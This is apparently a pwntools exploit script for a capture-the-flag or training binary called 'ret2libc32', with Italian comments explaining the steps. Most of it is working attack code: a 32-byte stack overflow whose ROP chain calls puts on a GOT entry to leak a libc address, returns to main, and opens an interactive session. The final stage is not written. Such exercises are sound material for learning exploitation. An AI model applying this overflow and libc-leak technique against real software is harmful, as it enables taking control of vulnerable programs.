#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template ret2libc32
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'ret2libc32')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR

# Use the specified remote libc version unless explicitly told to use the
# local system version with the `LOCAL_LIBC` argument.
# ./exploit.py LOCAL LOCAL_LIBC
libc = exe.libc

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX enabled
# PIE:        No PIE (0x8048000)
# Stripped:   No

puts_PLT_addr = 0x08049040
puts_GOT_addr = 0x804c010   # La GOT è una libreria con tutti cassetti, nel cassetto della puts ci sta il suo indirizzo originale della libc

gets_PLT_addr = 0x08049030
gets_GOT_addr = 0x804c00c

# trovato dopo
puts_libc_addr = 0xf7d14a60

main_addr = exe.symbols['main']

offset = 32


io = start()

print(io.recvuntil(b"Come get me\n").decode())

# Voglio tornare all'indirizzo di memoria della puts di libc, quindi:
# payload = b"A"*offset + p32(puts_PLT_addr) + p32(main_addr) + p32(puts_GOT_addr)

# Chiamiamo puts(), poi torniamo al main(), e passiamo come argomento la GOT di gets
payload = b"A"*offset + p32(puts_PLT_addr) + p32(main_addr) + p32(gets_GOT_addr)

print(payload)
io.sendline(payload)

leak_bytes = io.recv(4)
libc_puts_addr = u32(leak_bytes)

print(hex(libc_puts_addr))


io.interactive()

